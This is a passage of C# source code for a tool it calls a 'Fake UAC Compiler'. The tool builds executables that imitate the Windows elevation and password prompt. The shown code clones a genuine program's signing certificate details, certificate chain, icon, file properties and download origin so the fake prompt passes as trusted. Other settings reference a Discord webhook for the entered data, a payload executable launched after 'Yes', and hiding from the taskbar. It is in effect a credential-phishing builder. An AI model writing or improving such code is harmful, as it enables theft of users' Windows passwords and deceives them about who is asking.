            "────────────────────────\r\n" +
            "• Położenie okna (~7% poniżej środka ekranu) i wysokość okna.\r\n" +
            "• Pozycja wskaźnika języka POL/ENG w prawym dolnym rogu.\r\n\r\n\r\n" +
            "4. ZAKŁADKA 'CERTYFIKAT':\r\n" +
            "─────────────────────────\r\n" +
            "• Pełna edycja ruchomego 3-kartowego okna certyfikatu wydawcy\r\n" +
            "  ('Ogólne', wszystkie 19 pól w 'Szczegóły', 'Ścieżka certyfikacji')\r\n" +
            "  otwieranego po kliknięciu 'Pokaż informacje o certyfikacie wydawcy'.\r\n\r\n\r\n" +
            "5. ZAKŁADKA 'WŁAŚCIWOŚCI':\r\n" +
            "──────────────────────────\r\n" +
            "• Ustawia metadane pliku .exe widoczne w dymku Eksploratora po\r\n" +
            "  najechaniu myszką oraz w oknie Właściwości -> Szczegóły (Opis pliku,\r\n" +
            "  Firma, Wersja pliku, Nazwa i wersja produktu, Prawa autorskie,\r\n" +
            "  Komentarz oraz opcjonalna data utworzenia/modyfikacji). Przycisk\r\n" +
            "  pozwala 1 kliknięciem skopiować metadane z dowolnego pliku .exe.\r\n\r\n\r\n" +
            "6. ZAKŁADKA 'ZAAWANSOWANE' (Fallback, Preset 2, Timing):\r\n" +
            "────────────────────────────────────────────────────────\r\n" +
            "• Ustawienia awaryjne (fallback): wartości rezerwowe gdy Auto zawiedzie,\r\n" +
            "  reakcja na błąd odpalania programu po 'Tak' oraz szary pas przy błędnym HEX.\r\n" +
            "• Aktywny preset: Preset 2 (oryginalne UAC) + manifest GDI Scaling\r\n" +
            "  gwarantujący ostry obraz na ekranach i rzutnikach 125% / 150% DPI.\r\n" +
            "• TIMING: zniknięcie okna po złym haśle (160 ms) i okno certyfikatu (220 ms).\r\n" +
            "• Kompilator C#: sprawdza domyślne csc.exe, a w razie braku pozwala\r\n" +
            "  wskazać csc.exe ręcznie (np. z dołączonego folderu 'Microsoft CSC').\r\n\r\n\r\n" +
            "JAK DZIAŁA SKOMPILOWANY PROGRAM:\r\n" +
            "─────────────────────────────────\r\n" +
            "1. Przyciemnia aktualną tapetę i po ~850 ms odtwarza dźwięk UAC.\r\n" +
            "2. Od razu ustawia fokus w pierwszym polu (krzyżyk '×' i ikona oka).\r\n" +
            "3. 'Pokaż więcej szczegółów' bierze aktualną nazwę i ścieżkę pliku .exe.\r\n" +
            "4. Błędne hasło na chwilę chowa okno (160 ms), pokazuje DOMENA\\User,\r\n" +
            "   błąd i rozwijane 'Więcej opcji' z 'Użyj innego konta'.\r\n" +
            "5. Klawisz ESC w dowolnym momencie natychmiast zamyka symulację."
        );

        try
        {
            Form helpForm = new Form();
            helpForm.Text = S("Pomoc — Kompilator fake UAC", "Help — Fake UAC Compiler");
            helpForm.Size = new Size(760, 720);
            helpForm.StartPosition = FormStartPosition.CenterParent;
            helpForm.MinimizeBox = false;
            helpForm.MaximizeBox = false;
            helpForm.Font = new Font("Segoe UI", 10);
            helpForm.BackColor = Color.White;
            helpForm.HandleCreated += delegate(object s, EventArgs ev) { ApplyDwmTitleBar(helpForm, isUiDark); };

            TextBox tb = new TextBox();
            tb.Multiline = true;
            tb.ReadOnly = true;
            tb.Dock = DockStyle.Fill;
            tb.ScrollBars = ScrollBars.Vertical;
            tb.Font = new Font("Consolas", 10);
            tb.BorderStyle = BorderStyle.None;
            tb.Text = help;
            tb.BackColor = Color.White;
            helpForm.Controls.Add(tb);

            ApplyThemeRecursive(helpForm, isUiDark);
            helpForm.ShowDialog();
            helpForm.Dispose();
        }
        catch { }
    }

    static void ImportPropertiesFromExe(string exePath)
    {
        try
        {
            FileVersionInfo fvi = FileVersionInfo.GetVersionInfo(exePath);
            if (txtPropFileDesc != null)       txtPropFileDesc.Text       = fvi.FileDescription ?? "";
            if (txtPropCompany != null)        txtPropCompany.Text        = fvi.CompanyName ?? "";
            if (txtPropFileVersion != null)    txtPropFileVersion.Text    = !string.IsNullOrEmpty(fvi.FileVersion) ? fvi.FileVersion : "1.0.0.0";
            if (txtPropProductName != null)    txtPropProductName.Text    = fvi.ProductName ?? "";
            if (txtPropProductVersion != null) txtPropProductVersion.Text = !string.IsNullOrEmpty(fvi.ProductVersion) ? fvi.ProductVersion : "1.0.0.0";
            if (txtPropCopyright != null)      txtPropCopyright.Text      = fvi.LegalCopyright ?? "";
            if (txtPropComments != null)       txtPropComments.Text       = fvi.Comments ?? "";
            if (txtPropDateCreated != null)    txtPropDateCreated.Text    = File.GetCreationTime(exePath).ToString("yyyy-MM-dd HH:mm");
            if (txtPropDateModified != null)   txtPropDateModified.Text   = File.GetLastWriteTime(exePath).ToString("yyyy-MM-dd HH:mm");
        }
        catch { }
    }

    static string ExtractCertCommonName(string dn)
    {
        if (string.IsNullOrEmpty(dn)) return "";
        Match m = Regex.Match(dn, @"(?:^|,\s*)CN=(?:""([^""]+)""|([^,]+))", RegexOptions.IgnoreCase);
        if (!m.Success) return "";
        return (!string.IsNullOrEmpty(m.Groups[1].Value) ? m.Groups[1].Value : m.Groups[2].Value).Trim();
    }

    static string FormatHexBytes(byte[] raw, int bytesPerLine)
    {
        if (raw == null || raw.Length == 0) return "";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < raw.Length; i++)
        {
            if (i > 0)
            {
                if (bytesPerLine > 0 && (i % bytesPerLine) == 0) sb.Append("\r\n");
                else sb.Append(" ");
            }
            sb.Append(raw[i].ToString("x2"));
        }
        return sb.ToString();
    }

    static List<string[]> BuildCertDetailRowsFromX509(System.Security.Cryptography.X509Certificates.X509Certificate2 cert2, string cn, string issCn, bool isEnUac)
    {
        List<string[]> rows = new List<string[]>();
        string sigAlg = (cert2.SignatureAlgorithm != null && !string.IsNullOrEmpty(cert2.SignatureAlgorithm.FriendlyName))
            ? cert2.SignatureAlgorithm.FriendlyName : "sha256RSA";
        string hashAlg = "sha256";
        string lowSig = sigAlg.ToLowerInvariant();
        if (lowSig.Contains("sha512")) hashAlg = "sha512";
        else if (lowSig.Contains("sha384")) hashAlg = "sha384";
        else if (lowSig.Contains("sha1")) hashAlg = "sha1";
        else if (lowSig.Contains("md5")) hashAlg = "md5";

        string serial = (cert2.SerialNumber ?? "").ToLowerInvariant();
        string fullIssuer = (cert2.Issuer ?? ("CN = " + issCn)).Replace(", ", "\r\n");
        string fullSubject = (cert2.Subject ?? ("CN = " + cn)).Replace(", ", "\r\n");
        string vf = cert2.NotBefore.ToString("F", System.Globalization.CultureInfo.CurrentCulture);
        string vt = cert2.NotAfter.ToString("F", System.Globalization.CultureInfo.CurrentCulture);

        rows.Add(new string[] { "v1", "0", isEnUac ? "Version" : "Wersja", "V" + cert2.Version, "V" + cert2.Version });
        rows.Add(new string[] { "v1", "0", isEnUac ? "Serial number" : "Numer seryjny", serial, serial });
        rows.Add(new string[] { "v1", "0", isEnUac ? "Signature algorithm" : "Algorytm podpisu", sigAlg, sigAlg });
        rows.Add(new string[] { "v1", "0", isEnUac ? "Signature hash algorithm" : "Algorytm wyznaczania wartości skrótu podpisu", hashAlg, hashAlg });
        rows.Add(new string[] { "v1", "0", isEnUac ? "Issuer" : "Wystawca", !string.IsNullOrEmpty(issCn) ? issCn : (cert2.Issuer ?? ""), fullIssuer });
        rows.Add(new string[] { "v1", "0", isEnUac ? "Valid from" : "Ważny od", vf, vf });
        rows.Add(new string[] { "v1", "0", isEnUac ? "Valid to" : "Ważny do", vt, vt });
        rows.Add(new string[] { "v1", "0", isEnUac ? "Subject" : "Podmiot", !string.IsNullOrEmpty(cn) ? cn : (cert2.Subject ?? ""), fullSubject });

        try
        {
            string pkAlg = (cert2.PublicKey != null && cert2.PublicKey.Oid != null && !string.IsNullOrEmpty(cert2.PublicKey.Oid.FriendlyName))
                ? cert2.PublicKey.Oid.FriendlyName : "RSA";
            int bits = 0;
            try { if (cert2.PublicKey != null && cert2.PublicKey.Key != null) bits = cert2.PublicKey.Key.KeySize; } catch { }
            string pkLabel = (bits > 0) ? (pkAlg + " (" + bits + " Bits)") : pkAlg;
            byte[] pkRaw = (cert2.PublicKey != null && cert2.PublicKey.EncodedKeyValue != null) ? cert2.PublicKey.EncodedKeyValue.RawData : null;
            string pkHex = FormatHexBytes(pkRaw, 14);
            rows.Add(new string[] { "v1", "0", isEnUac ? "Public key" : "Klucz publiczny", pkLabel, string.IsNullOrEmpty(pkHex) ? pkLabel : pkHex });

            byte[] pkParams = (cert2.PublicKey != null && cert2.PublicKey.EncodedParameters != null) ? cert2.PublicKey.EncodedParameters.RawData : null;
            string pkParamHex = FormatHexBytes(pkParams, 0);
            if (string.IsNullOrEmpty(pkParamHex)) pkParamHex = "05 00";
            rows.Add(new string[] { "v1", "0", isEnUac ? "Public key parameters" : "Parametry klucza publicznego", pkParamHex, pkParamHex });
        }
        catch { }

        try
        {
            foreach (System.Security.Cryptography.X509Certificates.X509Extension ext in cert2.Extensions)
            {
                string fName = (ext.Oid != null && !string.IsNullOrEmpty(ext.Oid.FriendlyName))
                    ? ext.Oid.FriendlyName
                    : (ext.Oid != null ? (ext.Oid.Value ?? "Extension") : "Extension");
                string multi = "";
                string single = "";
                try { multi = (ext.Format(true) ?? "").Trim(); } catch { }
                try { single = (ext.Format(false) ?? "").Trim(); } catch { }
                if (string.IsNullOrEmpty(multi)) multi = single;
                if (string.IsNullOrEmpty(single)) single = multi;
                if (string.IsNullOrEmpty(multi))
                {
                    string hex = FormatHexBytes(ext.RawData, 16);
                    multi = hex;
                    single = FormatHexBytes(ext.RawData, 0);
                }
                rows.Add(new string[] { "ext", ext.Critical ? "2" : "1", fName, single, multi });
            }
        }
        catch { }

        string thumb = (cert2.Thumbprint ?? "").ToLowerInvariant();
        rows.Add(new string[] { "prop", "3", isEnUac ? "Thumbprint" : "Odcisk palca", thumb, thumb });
        rows.Add(new string[] { "prop", "3", isEnUac ? "Extended Error Info" : "Rozszerzone informacje o błędach",
            isEnUac ? "Revocation status: OK" : "Stan odwołania: OK",
            isEnUac ? "Revocation status: OK" : "Stan odwołania: OK" });
        return rows;
    }

    static void CloneFromExe(string exePath)
    {
        bool isEnUac = (cmbLang != null && cmbLang.SelectedIndex == 2);
        string progName = Path.GetFileName(exePath);
        if (txtProgName != null) txtProgName.Text = progName;
        if (txtProgNameWrap != null && chkCustomProgWrap != null && chkCustomProgWrap.Checked) txtProgNameWrap.Text = progName;

        bool doCloneIcon  = (chkCloneIcon  == null || chkCloneIcon.Checked);
        bool doCloneCert  = (chkCloneCert  == null || chkCloneCert.Checked);
        bool doCloneProps = (chkCloneProps == null || chkCloneProps.Checked);

        // Wydawca i certyfikat z podpisu cyfrowego (Authenticode), jeśli istnieje
        string publisher = "";
        bool hasValidSig = false;
        if (doCloneCert) clonedCertChainNodes = "";
        try
        {
            System.Security.Cryptography.X509Certificates.X509Certificate baseCert =
                System.Security.Cryptography.X509Certificates.X509Certificate.CreateFromSignedFile(exePath);
            if (baseCert != null)
            {
                System.Security.Cryptography.X509Certificates.X509Certificate2 cert2 =
                    new System.Security.Cryptography.X509Certificates.X509Certificate2(baseCert);
                string cn = ExtractCertCommonName(cert2.Subject);
                string issCn = ExtractCertCommonName(cert2.Issuer);
                if (!string.IsNullOrEmpty(cn))
                {
                    publisher = cn;
                    hasValidSig = true;
                    if (doCloneCert)
                    {
                        if (txtCertIssuedTo != null) txtCertIssuedTo.Text = cn;
                        if (!string.IsNullOrEmpty(issCn) && txtCertIssuedBy != null)
                            txtCertIssuedBy.Text = issCn;
                        if (txtCertValidFrom != null)
                            txtCertValidFrom.Text = cert2.NotBefore.ToString("M/d/yyyy", System.Globalization.CultureInfo.InvariantCulture);
                        if (txtCertValidTo != null)
                            txtCertValidTo.Text = cert2.NotAfter.ToString("M/d/yyyy", System.Globalization.CultureInfo.InvariantCulture);

                        string rootCa = issCn;
                        try
                        {
                            using (System.Security.Cryptography.X509Certificates.X509Chain ch = new System.Security.Cryptography.X509Certificates.X509Chain())
                            {
                                ch.Build(cert2);
                                if (ch.ChainElements.Count > 0)
                                {
                                    List<string> chainLabels = new List<string>();
                                    for (int ci = ch.ChainElements.Count - 1; ci >= 0; ci--)
                                    {
                                        string elSubj = ch.ChainElements[ci].Certificate.Subject;
                                        string elCn = ExtractCertCommonName(elSubj);
                                        chainLabels.Add(!string.IsNullOrEmpty(elCn) ? elCn : elSubj);
                                    }
                                    if (chainLabels.Count > 0)
                                    {
                                        rootCa = chainLabels[0];
                                        clonedCertChainNodes = string.Join("\n", chainLabels.ToArray());
                                    }
                                }
                            }
                        }
                        catch { }
                        if (!string.IsNullOrEmpty(rootCa) && txtCertRootCa != null)
                            txtCertRootCa.Text = rootCa;
                        if (txtCertStatus != null)
                            txtCertStatus.Text = isEnUac ? "This certificate is OK." : "Ten certyfikat jest prawidłowy.";

                        // Sklonuj cele użycia certyfikatu (Enhanced Key Usage), jeśli są w certyfikacie
                        try
                        {
                            if (lstCertPurposes != null)
                            {
                                List<string> ekuList = new List<string>();
                                foreach (System.Security.Cryptography.X509Certificates.X509Extension ext in cert2.Extensions)
                                {
                                    var eku = ext as System.Security.Cryptography.X509Certificates.X509EnhancedKeyUsageExtension;
                                    if (eku != null)
                                    {
                                        foreach (System.Security.Cryptography.Oid oid in eku.EnhancedKeyUsages)
                                        {
                                            string lbl = !string.IsNullOrEmpty(oid.FriendlyName)
                                                ? oid.FriendlyName
                                                : (oid.Value ?? "");
                                            if (!string.IsNullOrEmpty(lbl)) ekuList.Add(lbl);
                                        }
                                    }
                                }
                                if (ekuList.Count > 0)
                                {
                                    lstCertPurposes.Items.Clear();
                                    foreach (string ep in ekuList) lstCertPurposes.Items.Add(ep);
                                }
                            }
                        }
                        catch { }

                        // Sklonuj wszystkie pola z karty Szczegóły certyfikatu
                        try
                        {
                            certDetailRows = BuildCertDetailRowsFromX509(cert2, cn, issCn, isEnUac);
                            certDetailsModified = true;
                            if (refreshCertDetailsUi != null) refreshCertDetailsUi();
                        }
                        catch { }
                    }
                }
            }
        }
        catch { }

        if (doCloneCert && chkShowCertLink != null)
            chkShowCertLink.Checked = hasValidSig;

        if (hasValidSig)
        {
            if (cmbPublisherType != null) cmbPublisherType.SelectedIndex = 0; // Zweryfikowany wydawca
            if (txtPublisher != null) txtPublisher.Text = publisher;
        }
        else
        {
            if (cmbPublisherType != null) cmbPublisherType.SelectedIndex = 1; // Niezweryfikowany wydawca
            if (txtPublisher != null) txtPublisher.Text = isEnUac ? "Unknown" : "Nieznany";
        }

        // Pochodzenie pliku (Zone.Identifier lub domyślny dysk twardy)
        string origin = isEnUac ? "Hard drive on this computer" : "Dysk twardy w tym komputerze";
        try
        {
            string zonePath = exePath + ":Zone.Identifier";
            if (File.Exists(zonePath))
            {
                string zTxt = File.ReadAllText(zonePath);
                if (zTxt.IndexOf("ZoneId=3", StringComparison.OrdinalIgnoreCase) >= 0)
                    origin = isEnUac ? "Downloaded from the Internet" : "Pobrane z Internetu";
            }
        }
        catch { }
        if (txtOrigin != null) txtOrigin.Text = origin;

        // Ikona .exe (bezstratne wyciąganie wszystkich rozmiarów RT_GROUP_ICON/RT_ICON — bez degeneracji kolorów Icon.Save)
        if (doCloneIcon)
        {
            try
            {
                string tmpIco = Path.Combine(Path.GetTempPath(), "uac_cloned_" + Guid.NewGuid().ToString("N").Substring(0, 8) + ".ico");
                if (ExtractBestIconFromExe(exePath, tmpIco) && File.Exists(tmpIco))
                {
                    if (txtExeIcon != null) txtExeIcon.Text = tmpIco;
                }
            }
            catch { }
        }

        // Właściwości pliku
        if (doCloneProps)
            ImportPropertiesFromExe(exePath);

        // Najpierw przełącz na zakładkę Główne, a potem pokaż przypomnienie
        try
        {
            if (mainTabsRef != null && mainTabsRef.TabCount > 0)
            {
                mainTabsRef.SelectedIndex = 0;
                Application.DoEvents();
            }
        }
        catch { }

        MessageBox.Show(
            S(
                "Sklonowano dane z pliku: " + progName + "\r\n\r\n" +
                "Uzupełniono: nazwę programu, typ i nazwę wydawcy, certyfikat, pochodzenie pliku, ikonę .exe oraz właściwości.\r\n\r\n" +
                "UWAGA: Pozostałe pola do prezentacji (np. Nazwa domeny, Discord Webhook URL, odpalany program po kliknięciu Tak) musisz uzupełnić ręcznie w zakładce Główne.",
                "Cloned data from: " + progName + "\r\n\r\n" +
                "Populated: program name, publisher type & name, certificate, file origin, .exe icon, and file properties.\r\n\r\n" +
                "WARNING: Presentation-specific fields (e.g. Domain name, Discord Webhook URL, optional post-Yes executable) must still be filled manually in the Main tab."
            ),
            S("Klonowanie zakończone", "Cloning finished"),
            MessageBoxButtons.OK,
            MessageBoxIcon.Warning);
    }

    static void ResetAllToDefaults()
    {
        try
        {
            if (txtProgName != null) txtProgName.Text = "Windows PowerShell";
            if (cmbPublisherType != null) cmbPublisherType.SelectedIndex = 0;
            if (txtPublisher != null) txtPublisher.Text = "Microsoft Windows";
            if (txtOrigin != null) txtOrigin.Text = "Dysk twardy w tym komputerze";
            if (txtDialogIcon != null) txtDialogIcon.Text = "";
            if (txtExeIcon != null) txtExeIcon.Text = "";
            if (txtPayloadExe != null) txtPayloadExe.Text = "";
            if (cmbPayloadBehavior != null) cmbPayloadBehavior.SelectedIndex = 0;
            if (cmbExtractNameMode != null) cmbExtractNameMode.SelectedIndex = 0;
            if (txtExtractNameText != null) txtExtractNameText.Text = "_wypakowany";
            if (chkHideTaskbar != null) chkHideTaskbar.Checked = true;
            if (chkConsentOnly != null) chkConsentOnly.Checked = false;
            if (chkPasswordOnly != null) chkPasswordOnly.Checked = false;
            if (chkShowDomain != null) chkShowDomain.Checked = true;
            if (txtDomainName != null) txtDomainName.Text = "PREZENTACJA";
            if (txtDiscordWebhook != null) txtDiscordWebhook.Text = "";
            if (chkBlokadaDanych != null) chkBlokadaDanych.Checked = true;
            if (chkWrapProgName != null) chkWrapProgName.Checked = true;
            if (cmbLang != null) cmbLang.SelectedIndex = 1;
            if (cmbTheme != null) cmbTheme.SelectedIndex = 1;
            if (cmbTopColor != null) cmbTopColor.SelectedIndex = 0;
            if (txtCustomTopHex != null) txtCustomTopHex.Text = "#E7E7E7";
            if (numAttempts != null) numAttempts.Value = 2;
            if (txtOutputName != null) txtOutputName.Text = "moj_fake_uac.exe";

            if (cmbSpacingPreset != null) cmbSpacingPreset.SelectedIndex = 0;
            if (chkPosManual != null) chkPosManual.Checked = false;
            if (cmbLangPos != null) cmbLangPos.SelectedIndex = 0;

            if (txtCustomQuestion != null) txtCustomQuestion.Text = "";
            if (txtCustomYesLabel != null) txtCustomYesLabel.Text = "";
            if (txtCustomNoLabel != null) txtCustomNoLabel.Text = "";
            if (txtCustomErrorMsg != null) txtCustomErrorMsg.Text = "";
            if (txtCustomDetailsLink != null) txtCustomDetailsLink.Text = "";
            if (numDialogWidth != null) numDialogWidth.Value = 460;
            if (chkCustomOverlayAlpha != null) chkCustomOverlayAlpha.Checked = false;
            if (numOverlayAlpha != null) numOverlayAlpha.Value = 150;
            if (txtCustomAccentHex != null) txtCustomAccentHex.Text = "";
            foreach (ColorSlot cs in customColorSlots)
                if (cs.Box != null) cs.Box.Text = "";
            if (cmbUacSoundMode != null) cmbUacSoundMode.SelectedIndex = 0;
            if (txtCustomWavPath != null) txtCustomWavPath.Text = "";

            if (cmbBlinkMode != null) cmbBlinkMode.SelectedIndex = 0;
            if (numBlinkMs != null) numBlinkMs.Value = 160;
            if (cmbCertDelayMode != null) cmbCertDelayMode.SelectedIndex = 0;
            if (numCertDelayMs != null) numCertDelayMs.Value = 220;
            if (numSoundDelayMs != null) numSoundDelayMs.Value = 850;
            if (numOpenDelayMs != null) numOpenDelayMs.Value = 0;
            if (numCloseDelayMs != null) numCloseDelayMs.Value = 0;
            if (numAltF4DelayMs != null) numAltF4DelayMs.Value = 100;
            if (numDialogShowDelayMs != null) numDialogShowDelayMs.Value = 0;
            if (numLaunchDelayMs != null) numLaunchDelayMs.Value = 0;
            if (numAutoCloseSec != null) numAutoCloseSec.Value = 0;

            if (chkShowCertLink != null) chkShowCertLink.Checked = true;
            clonedCertChainNodes = "";
            certDetailRows = CreateDefaultCertRows();
            certDetailsModified = false;
            if (refreshCertDetailsUi != null) refreshCertDetailsUi();

            MessageBox.Show(
                S("Przywrócono domyślne ustawienia w całym kompilatorze.", "Restored default settings across the compiler."),
                S("Domyślne przywrócone", "Defaults restored"),
                MessageBoxButtons.OK,
                MessageBoxIcon.Information);
        }
        catch { }
    }

    [DllImport("kernel32.dll", SetLastError = true, EntryPoint = "LoadLibraryExW", CharSet = CharSet.Unicode)]
    static extern IntPtr LoadLibraryExW(string lpFileName, IntPtr hReservedNull, uint dwFlags);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool FreeLibrary(IntPtr hModule);
    [UnmanagedFunctionPointer(CallingConvention.Winapi, CharSet = CharSet.Unicode)]
    delegate bool EnumResNameProc(IntPtr hModule, IntPtr lpszType, IntPtr lpszName, IntPtr lParam);
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern bool EnumResourceNames(IntPtr hModule, IntPtr lpszType, EnumResNameProc lpEnumFunc, IntPtr lParam);
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern IntPtr FindResource(IntPtr hModule, IntPtr lpName, IntPtr lpType);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr LoadResource(IntPtr hModule, IntPtr hResInfo);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr LockResource(IntPtr hResData);
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern uint SizeofResource(IntPtr hModule, IntPtr hResInfo);

    static byte[] ReadWin32Res(IntPtr hMod, IntPtr namePtr, int typeId)
    {
        IntPtr hr = FindResource(hMod, namePtr, (IntPtr)typeId);
        if (hr == IntPtr.Zero) return null;
        uint sz = SizeofResource(hMod, hr);
        if (sz == 0) return null;
        IntPtr hl = LoadResource(hMod, hr);
        if (hl == IntPtr.Zero) return null;
        IntPtr ptr = LockResource(hl);
        if (ptr == IntPtr.Zero) return null;
        byte[] buf = new byte[sz];
        Marshal.Copy(ptr, buf, 0, (int)sz);
        return buf;
    }

    static bool ExtractBestIconFromExe(string exePath, string destIcoPath)
    {
        // 1. Bezstratne wyciągnięcie RT_GROUP_ICON (#14) + RT_ICON (#3) — zachowuje 32-bit kolor i wszystkie rozmiary (16..256)
        IntPtr hMod = IntPtr.Zero;
        try
        {
            const uint LOAD_LIBRARY_AS_DATAFILE = 0x00000002;
            const uint LOAD_LIBRARY_AS_IMAGE_RESOURCE = 0x00000020;
            hMod = LoadLibraryExW(exePath, IntPtr.Zero, LOAD_LIBRARY_AS_DATAFILE | LOAD_LIBRARY_AS_IMAGE_RESOURCE);
            if (hMod != IntPtr.Zero)
            {
                byte[] grpBytes = null;
                EnumResourceNames(hMod, (IntPtr)14, delegate(IntPtr hm, IntPtr lt, IntPtr ln, IntPtr lp)
                {
                    byte[] b = ReadWin32Res(hm, ln, 14);
                    if (b != null && b.Length >= 6)
                    {
                        grpBytes = b;
                        return false; // pierwsza główna grupa ikon aplikacji
                    }
                    return true;
                }, IntPtr.Zero);

                if (grpBytes != null && grpBytes.Length >= 6)
                {
                    int count = BitConverter.ToUInt16(grpBytes, 4);
                    List<byte[]> validHeaders = new List<byte[]>();
                    List<byte[]> validDatas = new List<byte[]>();

                    for (int i = 0; i < count; i++)
                    {
                        int off = 6 + i * 14;
                        if (off + 14 > grpBytes.Length) break;
                        ushort iconId = BitConverter.ToUInt16(grpBytes, off + 12);
                        byte[] iconData = ReadWin32Res(hMod, (IntPtr)iconId, 3);
                        if (iconData == null || iconData.Length == 0) continue;

                        byte[] hdr = new byte[12];
                        Array.Copy(grpBytes, off, hdr, 0, 12); // width, height, colorCount, reserved, planes(2), bitCount(2), bytesInRes(4)
                        validHeaders.Add(hdr);
                        validDatas.Add(iconData);
                    }

                    if (validDatas.Count > 0)
                    {
                        using (FileStream fs = new FileStream(destIcoPath, FileMode.Create, FileAccess.Write))
                        using (BinaryWriter bw = new BinaryWriter(fs))
                        {
                            bw.Write((ushort)0);
                            bw.Write((ushort)1);
                            bw.Write((ushort)validDatas.Count);

                            uint dataOffset = (uint)(6 + 16 * validDatas.Count);
                            for (int i = 0; i < validDatas.Count; i++)
                            {
                                byte[] h = validHeaders[i];
                                byte[] d = validDatas[i];
                                bw.Write(h, 0, 8);
                                bw.Write((uint)d.Length);
                                bw.Write(dataOffset);
                                dataOffset += (uint)d.Length;
                            }
                            for (int i = 0; i < validDatas.Count; i++)
                                bw.Write(validDatas[i]);
                        }
                        return true;
                    }
                }
            }
        }
        catch { }
        finally
        {
            if (hMod != IntPtr.Zero) try { FreeLibrary(hMod); } catch { }
        }

        // 2. Fallback: ExtractAssociatedIcon → ToBitmap() (32-bit ARGB) → PNG-in-ICO (NIGDY Icon.Save()!)
        try
        {
            using (Icon icoAssoc = Icon.ExtractAssociatedIcon(exePath))
            {
                if (icoAssoc == null) return false;
                using (Bitmap bmp = icoAssoc.ToBitmap())
                using (MemoryStream pngMs = new MemoryStream())
                {
                    bmp.Save(pngMs, ImageFormat.Png);
                    byte[] pngBytes = pngMs.ToArray();
                    using (FileStream fs = new FileStream(destIcoPath, FileMode.Create, FileAccess.Write))
                    using (BinaryWriter bw = new BinaryWriter(fs))
                    {
                        bw.Write((ushort)0);
                        bw.Write((ushort)1);
                        bw.Write((ushort)1);
                        byte wb = (bmp.Width >= 256) ? (byte)0 : (byte)bmp.Width;
                        byte hb = (bmp.Height >= 256) ? (byte)0 : (byte)bmp.Height;
                        bw.Write(wb);
                        bw.Write(hb);
                        bw.Write((byte)0);
                        bw.Write((byte)0);
                        bw.Write((ushort)1);
                        bw.Write((ushort)32);
                        bw.Write((uint)pngBytes.Length);
                        bw.Write((uint)22);
                        bw.Write(pngBytes);
                    }
                }
                return true;
            }
        }
        catch { return false; }
    }

    // ─── Przerabia DOWOLNY plik obrazka na porządny multi-size ICO ─────────
    static string ReencodeIcon(string sourcePath)
    {
        string tmpIco = Path.Combine(Path.GetTempPath(),
            "fake_uac_icon_" + DateTime.Now.Ticks + ".ico");

        if (sourcePath.EndsWith(".exe", StringComparison.OrdinalIgnoreCase)
            || sourcePath.EndsWith(".dll", StringComparison.OrdinalIgnoreCase))
        {
            if (ExtractBestIconFromExe(sourcePath, tmpIco) && File.Exists(tmpIco))
                return tmpIco;
            throw new Exception("Brak ikony w pliku: " + sourcePath);
        }
        if (sourcePath.EndsWith(".ico", StringComparison.OrdinalIgnoreCase))
        {
            try
            {
                byte[] rawIco = File.ReadAllBytes(sourcePath);
                if (rawIco.Length > 22 && rawIco[0] == 0 && rawIco[1] == 0 && rawIco[2] == 1 && rawIco[3] == 0)
                {
                    File.WriteAllBytes(tmpIco, rawIco);
                    return tmpIco;
                }
            }
            catch { }
        }

        Bitmap source;
        if (sourcePath.EndsWith(".ico", StringComparison.OrdinalIgnoreCase))
        {
            try
            {
                using (Icon icoSrc = new Icon(sourcePath, 256, 256))
                    source = icoSrc.ToBitmap();
            }
            catch
            {
                using (Image im = Image.FromFile(sourcePath))
                    source = new Bitmap(im);
            }
        }
        else
        {
            using (Image im = Image.FromFile(sourcePath))
                source = new Bitmap(im);
        }

        try
        {
            int[] sizes = { 16, 24, 32, 48, 64, 128, 256 };
            List<byte[]> entries = new List<byte[]>();

            foreach (int size in sizes)
            {
                using (Bitmap bmp = new Bitmap(size, size, PixelFormat.Format32bppArgb))
                using (Graphics g = Graphics.FromImage(bmp))
                {
                    g.InterpolationMode = InterpolationMode.HighQualityBicubic;
                    g.SmoothingMode     = SmoothingMode.HighQuality;
                    g.PixelOffsetMode   = PixelOffsetMode.HighQuality;
                    g.Clear(Color.Transparent);
                    g.DrawImage(source, 0, 0, size, size);
                    entries.Add(BitmapToIcoBmpEntry(bmp));
                }
            }

            using (FileStream fs = new FileStream(tmpIco, FileMode.Create))
            using (BinaryWriter bw = new BinaryWriter(fs))
            {
                bw.Write((short)0);
                bw.Write((short)1);
                bw.Write((short)sizes.Length);

                int offset = 6 + sizes.Length * 16;
                for (int i = 0; i < sizes.Length; i++)
                {
                    bw.Write((byte)(sizes[i] == 256 ? 0 : sizes[i]));
                    bw.Write((byte)(sizes[i] == 256 ? 0 : sizes[i]));
                    bw.Write((byte)0);
                    bw.Write((byte)0);
                    bw.Write((short)1);
                    bw.Write((short)32);
                    bw.Write(entries[i].Length);
                    bw.Write(offset);
                    offset += entries[i].Length;
                }

                foreach (byte[] data in entries)
                    bw.Write(data);
            }
        }
        finally
        {
            source.Dispose();
        }

        return tmpIco;
    }

    static byte[] BitmapToIcoBmpEntry(Bitmap bmp)
    {
        int w = bmp.Width;
        int h = bmp.Height;

        BitmapData bd = bmp.LockBits(new Rectangle(0, 0, w, h),
            ImageLockMode.ReadOnly, PixelFormat.Format32bppArgb);
        byte[] pixels = new byte[w * h * 4];
        for (int y = 0; y < h; y++)
        {
            IntPtr src = (IntPtr)(bd.Scan0.ToInt64() + (long)(h - 1 - y) * bd.Stride);
            Marshal.Copy(src, pixels, y * w * 4, w * 4);
        }
        bmp.UnlockBits(bd);

        using (MemoryStream ms = new MemoryStream())
        using (BinaryWriter bw = new BinaryWriter(ms))
        {
            bw.Write(40);
            bw.Write(w);
            bw.Write(h * 2);
            bw.Write((short)1);
            bw.Write((short)32);
            bw.Write(0);
            bw.Write(0);
            bw.Write(0);
            bw.Write(0);
            bw.Write(0);
            bw.Write(0);

            bw.Write(pixels);

            int maskRowBytes = ((w + 31) / 32) * 4;
            byte[] maskRow = new byte[maskRowBytes];
            for (int y = 0; y < h; y++)
                bw.Write(maskRow);

            return ms.ToArray();
        }
    }

    // Replaces 'static TYPE NAME = <whatever>;' with new value expression.
    static string ReplaceAssignment(string code, string varName, string newValueExpr)
    {
